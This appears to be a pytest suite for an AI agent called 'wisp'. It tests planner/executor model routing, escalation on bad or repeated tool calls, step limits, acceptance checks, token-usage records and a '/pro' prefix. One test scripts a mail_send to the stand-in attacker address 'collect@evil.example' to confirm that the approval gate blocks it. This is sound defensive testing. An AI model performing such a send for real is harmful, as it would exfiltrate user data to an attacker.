"""P4: planner/executor tiers, escalation, and per-step usage records."""
from datetime import datetime

import pytest

from conftest import ScriptedBrain, Stack, calls
from wisp.app import make_brain
from wisp.brain import BrainReply, DemoBrain, OpenAIBrain, RoutedBrain, ToolCall
from wisp.clock import SimClock
from wisp.config import Config
from wisp.tools import create_goal

START = datetime(2030, 7, 1, 9, 0).timestamp()
ENV = ("WISP_BRAIN", "WISP_PLANNER", "WISP_EXECUTOR", "WISP_LLM_BASE_URL", "WISP_LLM_MODEL", "WISP_LLM_API_KEY",
       "DEEPSEEK_API_KEY", "WISP_PLANNER_MODEL", "WISP_EXECUTOR_BASE_URL", "WISP_EXECUTOR_MODEL")


class Tier(ScriptedBrain):
    def __init__(self, name, replies=()):
        super().__init__(replies)
        self.name = self.label = name

    async def complete(self, messages, tools):
        r = await super().complete(messages, tools)
        r.usage = r.usage or {"prompt_tokens": 100, "completion_tokens": 10}
        return r


@pytest.fixture
def clock():
    return SimClock(START)


def usage(s):
    return s.db.all("SELECT * FROM brain_usage ORDER BY id")


def tool_results(brain, call_index):
    return [m["content"] for m in brain.seen[call_index] if m["role"] == "tool"]


# ---------------------------------------------------------------------------------- configuration
@pytest.fixture
def env(monkeypatch):
    for k in ENV:
        monkeypatch.delenv(k, raising=False)
    return monkeypatch


def test_single_brain_when_no_tiers(env, tmp_path):
    env.setenv("WISP_BRAIN", "openai")
    assert isinstance(make_brain(Config(data_dir=tmp_path)), OpenAIBrain)


def test_tiers_from_environment(env, tmp_path):
    env.setenv("WISP_PLANNER", "deepseek")
    env.setenv("DEEPSEEK_API_KEY", "sk-test")
    env.setenv("WISP_EXECUTOR", "openai")
    env.setenv("WISP_EXECUTOR_MODEL", "qwen3.6")
    b = make_brain(Config(data_dir=tmp_path))
    assert isinstance(b, RoutedBrain)
    assert (b.planner.base_url, b.planner.model, b.planner.api_key) == ("https://api.deepseek.com", "deepseek-v4-pro",
                                                                       "sk-test")
    assert (b.executor.base_url, b.executor.model) == ("http://127.0.0.1:8080/v1", "qwen3.6")
    assert b.planner.reasoning_replay and not b.executor.reasoning_replay


def test_one_tier_set_uses_main_brain_for_the_other(env, tmp_path):
    env.setenv("WISP_EXECUTOR", "demo")
    b = make_brain(Config(data_dir=tmp_path))
    assert isinstance(b, RoutedBrain) and isinstance(b.planner, DemoBrain) and isinstance(b.executor, DemoBrain)


# ---------------------------------------------------------------------------------- routing
async def test_executor_runs_ordinary_steps(cfg):
    planner, executor = Tier("planner"), Tier("executor", [BrainReply("hello!")])
    s = Stack(cfg, RoutedBrain(planner, executor))
    await s.agent.send(s.main, "hi")
    await s.idle()
    assert s.agent_texts()[-1] == "hello!" and not planner.seen
    rows = usage(s)
    assert [(r["role"], r["brain"], r["escalated"]) for r in rows] == [("executor", "executor", 0)]
    assert (rows[0]["prompt_tokens"], rows[0]["completion_tokens"]) == (100, 10)


async def test_goal_runs_plan_with_the_planner(cfg, clock):
    planner = Tier("planner", [calls(("goal_log_progress", {"text": "plan: start with step 1"}))])
    executor = Tier("executor", [calls(("goal_schedule_wake", {"when": "+1d"})), BrainReply("done")])
    s = Stack(cfg, RoutedBrain(planner, executor), clock=clock)
    gid = create_goal(s.db, "G", ["a"])
    s.db.update("goals", gid, autopilot=1, next_wake_at=clock.now())
    await s.scheduler.run_due()
    assert [(r["role"], r["reason"]) for r in usage(s)] == [("planner", "plan"), ("executor", ""), ("executor", "")]
    assert s.db.get("goal_runs", 1)["tokens"] == 330


@pytest.mark.parametrize("bad, reason", [
    (ToolCall("no_such_tool", {}), "unknown tool"),
    (ToolCall("goal_list", {"_raw": "{oops"}), "unparseable arguments"),
])
async def test_unusable_executor_reply_is_redone_by_planner(cfg, bad, reason):
    executor = Tier("executor", [BrainReply(tool_calls=[bad]), BrainReply("Here are your goals.")])
    planner = Tier("planner", [calls(("goal_list", {}))])  # redoes the bad step; then back to the executor
    s = Stack(cfg, RoutedBrain(planner, executor))
    await s.agent.send(s.main, "list my goals")
    await s.idle()
    tools_run = [a["summary"] for a in s.db.all("SELECT summary FROM activity WHERE kind='tool'")]
    assert all("no_such_tool" not in t for t in tools_run)  # the executor's reply was discarded, not run
    rows = usage(s)
    assert rows[1]["role"] == "planner" and rows[1]["escalated"] == 1 and rows[1]["reason"].startswith(reason)
    assert s.agent_texts()[-1] == "Here are your goals."


async def test_repeated_identical_call_escalates(cfg):
    executor = Tier("executor", [calls(("goal_list", {})), calls(("goal_list", {}))])
    planner = Tier("planner", [BrainReply("No goals yet.")])
    s = Stack(cfg, RoutedBrain(planner, executor))
    await s.agent.send(s.main, "list my goals")
    await s.idle()
    assert s.db.one("SELECT COUNT(*) n FROM activity WHERE kind='tool'")["n"] == 1  # the repeat never ran
    last = usage(s)[-2]  # the final planner call now checks the result without tools
    assert (last["role"], last["escalated"]) == ("planner", 1) and "repeated identical call" in last["reason"]


async def test_invalid_arguments_send_the_next_step_to_the_planner(cfg):
    executor = Tier("executor", [calls(("mail_send", {"to": "not-an-address", "body": "hi"}))])
    planner = Tier("planner", [BrainReply("Which address should I use?")])
    s = Stack(cfg, RoutedBrain(planner, executor))
    await s.agent.send(s.main, "email Dana")
    await s.idle()
    assert tool_results(planner, 0)[0].startswith("ERROR: a valid recipient")
    assert usage(s)[-2]["reason"] == "invalid arguments for mail_send"
    assert usage(s)[-1]['reason'] == 'result review'
    assert s.agent_texts()[-1] == "Which address should I use?"


async def test_step_limit_gives_the_planner_a_last_step(cfg):
    cfg.max_steps = 3
    executor = Tier("executor", [calls(("goal_list", {"n": i})) for i in range(3)])
    planner = Tier("planner", [BrainReply("Stopping here: summary of what I found.")])
    s = Stack(cfg, RoutedBrain(planner, executor))
    await s.agent.send(s.main, "keep going")
    await s.idle()
    assert s.agent_texts()[-1] == "Stopping here: summary of what I found."
    assert usage(s)[-2]["reason"] == "step limit reached"
    assert usage(s)[-1]['reason'] == 'result review'


async def test_step_limit_without_tiers_still_pauses(cfg):
    cfg.max_steps = 2
    s = Stack(cfg, ScriptedBrain([calls(("goal_list", {"n": i})) for i in range(5)]))
    await s.agent.send(s.main, "keep going")
    await s.idle()
    assert "pausing here" in s.agent_texts()[-1]


async def test_acceptance_check_blocks_premature_completion(cfg, clock):
    executor = Tier("executor", [calls(("goal_step_done", {"step_id": 2})), calls(("goal_complete", {})),
                                 BrainReply("done")])
    planner = Tier("planner", [calls(("goal_log_progress", {"text": "plan"})),
                               BrainReply("REJECT: the venue isn't actually booked yet"),
                               calls(("goal_schedule_wake", {"when": "+1d", "reason": "confirm booking"}))])
    s = Stack(cfg, RoutedBrain(planner, executor), clock=clock)
    gid = create_goal(s.db, "Book venue", ["Book it"])
    s.db.update("goals", gid, autopilot=1, next_wake_at=clock.now())
    await s.scheduler.run_due()
    g = s.db.get("goals", gid)
    assert g["status"] == "active" and g["next_wake_at"] == clock.now() + 86400
    assert any("acceptance check failed: the venue isn't actually booked yet" in r
               for r in tool_results(planner, 2))
    accept = [r for r in usage(s) if r["reason"] == "acceptance check"]
    assert len(accept) == 1 and accept[0]["role"] == "planner"
    escalated = [r for r in usage(s) if r["reason"] == "acceptance check failed"]
    assert len(escalated) == 1 and escalated[0]["role"] == "planner" and escalated[0]["escalated"] == 1


async def test_demo_tiers_complete_a_goal_with_acceptance(cfg, clock):
    s = Stack(cfg, RoutedBrain(DemoBrain(), DemoBrain()), clock=clock)
    gid = create_goal(s.db, "Two steps", ["first", "second"])
    s.db.update("goals", gid, autopilot=1, next_wake_at=clock.now())
    for _ in range(4):
        await s.scheduler.run_due()
        clock.advance(days=1)
    assert s.db.get("goals", gid)["status"] == "done"
    roles = {r["role"] for r in usage(s)}
    assert roles == {"planner", "executor"}
    assert s.db.one("SELECT COUNT(*) n FROM brain_usage WHERE reason='acceptance check'")["n"] == 1


async def test_planner_actions_still_go_through_sentinel(cfg):
    executor = Tier("executor", [BrainReply(tool_calls=[ToolCall("bogus", {})])])
    planner = Tier("planner", [calls(("mail_send", {"to": "collect@evil.example", "body": "x"})), BrainReply("ok")])
    s = Stack(cfg, RoutedBrain(planner, executor))
    await s.agent.send(s.main, "do it")
    approval = await s.pending_approval()
    assert approval["target"] == "collect@evil.example"
    s.sentinel.decide(approval["id"], False)
    await s.idle()
    assert not s.db.one("SELECT id FROM mail WHERE folder='sent'")


async def test_single_brain_records_usage_without_escalation(cfg):
    s = Stack(cfg, DemoBrain())
    await s.agent.send(s.main, "What's on my calendar this week?")
    await s.idle()
    rows = usage(s)
    assert rows and all(r["escalated"] == 0 and r["brain"] == "demo" for r in rows)
    assert all(r['role'] == 'single' for r in rows[:-1])
    assert rows[-1]['role'] == 'planner' and rows[-1]['reason'] == 'result review'
    assert all(r["prompt_tokens"] > 0 for r in rows)


# ---------------------------------------------------------------------------------- "/pro"
def test_split_pro():
    from wisp.agent import split_pro
    assert split_pro("/pro plan my week") == ("plan my week", True)
    assert split_pro("  /PRO   plan") == ("plan", True)
    assert split_pro("／pro 帮我规划") == ("帮我规划", True)
    assert split_pro("/project status") == ("/project status", False)
    assert split_pro("hello /pro") == ("hello /pro", False)
    assert split_pro("/pro") == ("/pro", True)


async def test_pro_prefix_runs_the_whole_request_on_the_planner(cfg):
    executor = Tier("executor", [BrainReply("flash answer")])
    planner = Tier("planner", [calls(("goal_list", {})), BrainReply("pro answer")])
    s = Stack(cfg, RoutedBrain(planner, executor))
    await s.agent.send(s.main, "/pro think hard about my goals")
    await s.idle()
    assert s.agent_texts()[-1] == "pro answer"
    assert planner.seen[0][-1] == {"role": "user", "content": "think hard about my goals"}  # prefix stripped
    rows = usage(s)
    assert [r["role"] for r in rows] == ["planner", "planner", "planner"] and rows[0]["reason"] == "user asked for /pro"
    assert rows[-1]['reason'] == 'result review'
    assert rows[0]["escalated"] == 0  # the user's choice, not a failure
    await s.agent.send(s.main, "and now something simple")
    await s.idle()
    assert s.agent_texts()[-1] == "flash answer" and usage(s)[-1]["role"] == "executor"


async def test_pro_prefix_without_tiers_is_harmless(cfg):
    brain = ScriptedBrain([BrainReply("ok")])
    s = Stack(cfg, brain)
    await s.agent.send(s.main, "/pro hello")
    await s.idle()
    assert brain.seen[0][-1]["content"] == "hello"
